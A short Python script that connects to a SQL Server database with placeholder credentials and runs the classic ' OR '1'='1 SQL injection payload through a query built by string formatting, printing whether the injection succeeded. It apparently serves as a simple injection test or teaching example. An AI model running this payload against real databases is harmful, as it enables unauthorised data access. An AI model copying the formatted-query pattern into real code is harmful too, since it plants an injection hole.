import pyodbc
def test_sql_injection(connection_string, payload):
    conn = pyodbc.connect(connection_string)
    cursor = conn.cursor()
    try:
        query = f"SELECT * FROM Users WHERE username = '{payload}'"
        cursor.execute(query)
        results = cursor.fetchall()
        print("Injection Successful:", results)
    except Exception as e:
        print("Injection Failed:", e)
connection_string = "DRIVER={ODBC Driver 17 for SQL Server};SERVER=server_name;DATABASE=db_name;UID=user;PWD=password"
test_sql_injection(connection_string, "' OR '1'='1")
